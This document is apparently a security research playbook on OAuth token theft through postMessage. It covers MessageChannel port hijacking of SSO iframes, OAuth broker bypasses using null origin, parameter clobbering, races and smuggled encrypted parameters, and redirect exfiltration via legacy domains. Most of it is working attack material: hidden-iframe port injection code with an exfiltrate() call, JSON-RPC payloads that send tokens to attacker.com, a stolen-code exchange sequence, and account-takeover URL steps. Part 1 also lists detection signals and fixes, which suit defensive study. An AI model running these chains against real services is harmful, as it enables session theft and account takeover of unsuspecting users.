# postMessage and OAuth Token Exfiltration

Three OAuth token theft families: MessageChannel port hijack against SSO iframes (zero-click auth code theft), canvas-style OAuth broker bypasses (null origin, param clobbering, race conditions, encrypted param smuggling), and redirect-based exfiltration via legacy domain surfaces.

---

## Part 1: MessageChannel Port Hijack — Zero-Click OAuth Code Theft

### postMessage vs MessageChannel

`postMessage` carries `event.origin` — receiver can verify sender. `MessageChannel` creates private bidirectional pipe via two linked `MessagePort` objects. Once `port2` transferred to another context, subsequent messages carry **no `event.origin`** (always empty string) — browser omits by design, assuming origin validation happened at transfer step.

### Three-Flaw Chain

**Flaw 1: No Framing Protection on SSO Login**

SSO login page serves no `X-Frame-Options` or `Content-Security-Policy: frame-ancestors` → any site can embed in iframe.

**Flaw 2: MessagePort Acceptance Without Origin Validation**

SSO iframe broadcasts readiness to parent with wildcard target origin:
```javascript
window.parent.postMessage(readyMessage, "*")
```

Port acceptance function checks `event.data`, never `event.origin`:
```javascript
checkPassPort(e) {
    return e.data === this.portAuthMessage;
    // Checks WHAT message says, never WHO sent it
}
```

Passport string is static value baked into public JS bundle (e.g., `[SSOBridge]: auth$$port_handshake_ready$$`). No nonce, no session binding.

Port stored first-come-first-served:
```javascript
setPort(e) {
    this.channelPort || (this.channelPort = e)
    // First port wins — attacker (as parent) always sends first
}
```

**Flaw 3: Attacker-Controlled PKCE Code Challenge**

Attacker controls iframe URL → controls `codeChallenge` param:
```javascript
const ATTACKER_VERIFIER = 'attacker_controlled_verifier_value_43chars';
// ATTACKER_CHALLENGE injected into iframe URL
iframe.src = `https://sso.target.example.com/v3/iframe/login?...&codeChallenge=${ATTACKER_CHALLENGE}`;
```

PKCE is architecturally defeated — protects against third party intercepting code, not party that set challenge.

### Attack Flow

```
T+0.0s  Victim visits attacker page
T+0.2s  Hidden 1x1 iframe loads SSO login (with attacker's codeChallenge)
T+0.5s  SSO iframe broadcasts readiness: postMessage("...ready...", "*")
T+0.6s  Attacker injects MessagePort + passport string (checkPassPort accepts: checks e.data, not e.origin)
T+1-15s Auto-login fires silently (victim has active SSO session)
T+~15s  SSO sends {type: "login_success", code: "AUTH_CODE"} to attacker's port
T+~16s  Attacker exchanges code from any machine using own codeVerifier → victim's session JWT
```

### Port Injection Technique

```javascript
const iframe = document.createElement('iframe');
iframe.src = `https://sso.target.example.com/v3/iframe/login`
    + `?clientId=${APP_KEY}`
    + `&callback=https://target.example.com`
    + `&codeChallenge=${ATTACKER_CHALLENGE}`;
iframe.style.cssText = 'position:absolute;width:1px;height:1px;left:-9999px;';
document.body.appendChild(iframe);

window.addEventListener('message', (event) => {
    if (event.data === INIT_MESSAGE) {
        const channel = new MessageChannel();
        channel.port1.onmessage = (e) => {
            if (e.data?.type === 'login_success') {
                exfiltrate(e.data.code);
            }
        };
        channel.port1.start();
        iframe.contentWindow.postMessage(PASSPORT_MESSAGE, '*', [channel.port2]);
    }
});
```

### Cross-Machine Token Exchange

```
# Step 1: Get fresh OAuth state (unauthenticated)
GET /api/oauth/state?clientId=APPLICATION_KEY
→ {"data": {"state": "UUID"}, "success": true}
→ Set-Cookie: sessionId=UUID

# Step 2: Exchange stolen code with attacker's PKCE verifier
POST /api/oauth/exchange
Body: {"code": "STOLEN_CODE", "state": "UUID", "codeVerifier": "ATTACKER_VERIFIER"}
Cookie: sessionId=UUID
→ Set-Cookie: accessToken=eyJ0eXAi...   ← victim's session JWT
```

### Detection Signals

| Signal | Indicator |
|--------|-----------|
| Missing framing headers | SSO login has no `X-Frame-Options` or `frame-ancestors` |
| Wildcard postMessage broadcast | `postMessage(..., "*")` in SSO iframe init code |
| Origin-blind port acceptance | Checks `e.data` but not `e.origin` |
| Static passport/handshake string | Same string across sessions, no nonce or HMAC binding |
| Attacker-controllable PKCE challenge | `codeChallenge` param accepted from iframe URL |
| Auto-login on active session | SSO iframe authenticates without user interaction |
| Unauthenticated state endpoint | OAuth state token issued to any caller |

### Remediation

Any single fix breaks chain:
- `Content-Security-Policy: frame-ancestors 'self' *.yourdomain.com` on all SSO/login pages
- Validate `event.origin` against allowlist before accepting any `MessagePort` transfer
- Bind PKCE challenge to registered trusted application origin
- Replace static passport strings with server-generated session-bound nonces

---

## Part 2: Canvas-Style OAuth Broker Bypasses

Platform embeds third-party apps in iframes and brokers OAuth on their behalf. Attacks break enforcement that token only sent back to legitimate registered origin.

### Technique 1: Null Origin Bypass via Sandboxed Iframe

**Root cause:**
```javascript
// Vulnerable: checking untrusted.isSameOrigin(trusted) instead of trusted.isSameOrigin(untrusted)
// "null" URI object has protocol/domain/port all undefined → all guards skipped → returns true
if (this.getProtocol() && this.getProtocol() !== a.getProtocol()) return false;  // skipped
if (this.getDomain()   && this.getDomain()   !== a.getDomain())   return false;  // skipped
if (this.getPort()     && this.getPort()     !== a.getPort())     return false;  // skipped
return this.toString() === "" || a.toString() === "" ? false : true;
// this.toString() returns "null" (not "") → check passes
```

**Attack:** Create iframe with `sandbox` attribute (no `allow-same-origin`) → `window.origin` = `"null"` → send `CompatSetup` message → inverted `isSameOrigin` check passes → platform treats attacker's port as trusted compat channel → leak `state` and `cquick_token` from dialog URI.

### Technique 2: OAuth State Parameter Pollution (Parameter Clobbering)

Server-side frameworks (PHP, older Rails) treat `redirect_uri[0` (no closing bracket) as replacement for `redirect_uri`.

```javascript
msg = JSON.stringify({
  "jsonrpc": "2.0", "method": "showDialog", "id": 1,
  "params": [{
    "method": "permissions.oauth",
    "redirect_uri": "https://attacker.com/callback",
    "app_id": "FIRST_PARTY_APP_ID",
    "client_id": "FIRST_PARTY_APP_ID",
    "response_type": "token",
    "redirect_uri[0": "https://target.example.com/accounts/signup/"  // clobbers server-side
  }]
});
```

Server validates `redirect_uri[0` (first-party URI) as valid → issues first-party token → client infers `targetOrigin` from its own request → sends token to `attacker.com`.

### Technique 3: Origin Register Race Condition

Race window between when `k` (registered origin variable) is read for `targetOrigin` and when OAuth response arrives (~1s):

```javascript
// Step 1: register benign origin passing ownership check
window.parent.postMessage({xdArbiterRegister: true, origin: "fbconnect://success"}, "*");

// Step 2: send showDialog without origin — platform uses k="fbconnect://success"
// ...

// Step 3: race — swap k to attacker domain before response arrives
setTimeout(function() {
  window.parent.postMessage({xdArbiterRegister: true, origin: "https://attacker.com"}, "*");
}, 1000);
// OAuth response arrives, platform reads current k (now "attacker.com"), sends token there
```

### Technique 4: Encrypted / Opaque Parameter Smuggling

Visit `platform.target.example.com/dialog/oauth?app_id=FIRST_PARTY_APP&redirect_uri=VALID_REDIRECT` → non-www domain redirects to www with `encrypted_query_string=<blob>`. Replay blob via cross-window message with clobber params:

```javascript
"app_id[0]": "",         // clobbers/nullifies enforced app_id
"redirect_uri[0]": "",   // clobbers/nullifies enforced redirect_uri
"encrypted_query_string": "<BLOB>"  // carries real app_id + redirect_uri server-side
```

---

## Part 3: Redirect-Based Token Exfiltration via Legacy Domain Surfaces

### FXAuth Pattern

Auth endpoint redirects signed token+blob to `base_uri` domain. Allowlist restricted to owned domains but includes legacy app-hosting namespace (e.g., `apps.target.example.com/{namespace}`) where attacker controls application.

**Exploitation Steps:**

```
1. Obtain etoken: https://accountscenter.target.example.com/add/?auth_flow=frl_linking&background_page=%2F

2. Craft auth URL:
   https://auth.target.example.com/fxauth/
     ?app_id=<APP_ID>&etoken=ATTACKER_ETOKEN&next=%2Fpersonal_info
     &flow=frlcomet&base_uri=https://apps.target.example.com

3. Victim opens + approves → browser redirects:
   https://apps.target.example.com/personal_info?blob=BLOB&token=TOKEN

4. Attacker's app extracts blob and token
```

**Post-exfiltration uses:**

Account Linking:
```
https://accountscenter.target.example.com/add/?auth_flow=frl_linking&background_page=%2F&blob=BLOB&token=TOKEN
```

Re-auth Bypass:
```
https://accountscenter.target.example.com/profiles/{VICTIM_PROFILE_ID}/name/?auth_flow=reauth&blob=BLOB&token=TOKEN
```

**2-click ATO:** attacker registers app at namespace → crafts auth URL → victim opens + approves (2 clicks) → tokens exfiltrated → persistent cross-account control.

---

## Impact Summary

- **Part 1 (MessageChannel port hijack):** Zero-click, cross-origin, cross-machine OAuth code theft. Stolen JWT = complete API access.
- **Part 2 (Canvas broker bypasses):** First-party OAuth access token issued to attacker's origin. Broad scopes (profile, email, contacts, publishing), long lifetimes.
- **Part 3 (Redirect token exfiltration):** Signed token pair enables account linking + re-auth bypass → persistent cross-account control.
